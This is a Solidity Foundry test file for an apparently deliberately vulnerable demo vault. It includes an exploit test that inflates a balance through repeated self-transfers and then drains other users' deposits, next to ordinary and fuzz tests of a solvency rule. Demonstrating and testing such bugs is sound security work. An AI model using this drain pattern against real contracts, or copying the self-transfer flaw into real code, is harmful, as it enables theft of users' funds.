// SPDX-License-Identifier: MIT
pragma solidity 0.8.39;

import {Test} from "forge-std/Test.sol";
import {VulnerableVault} from "../src/VulnerableVault.sol";

contract VulnerableVaultTest is Test {
    VulnerableVault internal vault;
    address internal honest = makeAddr("honest");
    address internal attacker = makeAddr("attacker");
    address internal other = makeAddr("other");

    function setUp() public {
        vault = new VulnerableVault();
        vm.deal(honest, 10 ether);
        vm.deal(attacker, 1 ether);
        vm.prank(honest);
        vault.deposit{value: 10 ether}();
    }

    function _covered() internal view returns (bool) {
        uint256 claims =
            vault.balanceOf(honest) + vault.balanceOf(attacker) + vault.balanceOf(other);
        return address(vault).balance >= claims;
    }

    function test_DepositAndWithdraw() public {
        vm.startPrank(attacker);
        vault.deposit{value: 1 ether}();
        vault.withdraw(1 ether);
        vm.stopPrank();
        assertEq(attacker.balance, 1 ether);
        assertEq(vault.balanceOf(attacker), 0);
        assertTrue(_covered());
    }

    function test_WithdrawMoreThanBalanceReverts() public {
        vm.prank(attacker);
        vm.expectRevert(VulnerableVault.InsufficientBalance.selector);
        vault.withdraw(1);
    }

    function test_TransferToOtherKeepsRule() public {
        vm.startPrank(attacker);
        vault.deposit{value: 1 ether}();
        vault.transfer(other, 1 ether);
        vm.stopPrank();
        assertEq(vault.balanceOf(other), 1 ether);
        assertEq(vault.balanceOf(attacker), 0);
        assertTrue(_covered());
    }

    /// The fake PoC of the demo: valid calls that do not break the rule.
    function test_FakePocKeepsRule() public {
        vm.startPrank(attacker);
        vault.deposit{value: 1 ether}();
        vault.transfer(other, 0.5 ether);
        vault.withdraw(0.5 ether);
        vm.stopPrank();
        assertTrue(_covered());
        assertEq(attacker.balance, 0.5 ether);
    }

    /// The real exploit of the demo: self-transfers inflate the balance, then drain.
    function test_SelfTransferDrainsVault() public {
        vm.startPrank(attacker);
        vault.deposit{value: 1 ether}();
        for (uint256 i = 0; i < 4; i++) {
            vault.transfer(attacker, vault.balanceOf(attacker));
        }
        assertFalse(_covered());
        vault.withdraw(11 ether);
        vm.stopPrank();
        assertEq(attacker.balance, 11 ether);
        assertEq(address(vault).balance, 0);
        assertEq(vault.balanceOf(honest), 10 ether);
    }

    /// Without self-transfers the rule holds for any amounts.
    function testFuzz_TransfersToOthersKeepRule(uint96 deposit, uint96 sent, uint96 out) public {
        vm.deal(attacker, deposit);
        vm.startPrank(attacker);
        vault.deposit{value: deposit}();
        uint256 s = bound(sent, 0, deposit);
        vault.transfer(other, s);
        uint256 w = bound(out, 0, deposit - s);
        vault.withdraw(w);
        vm.stopPrank();
        assertTrue(_covered());
    }
}
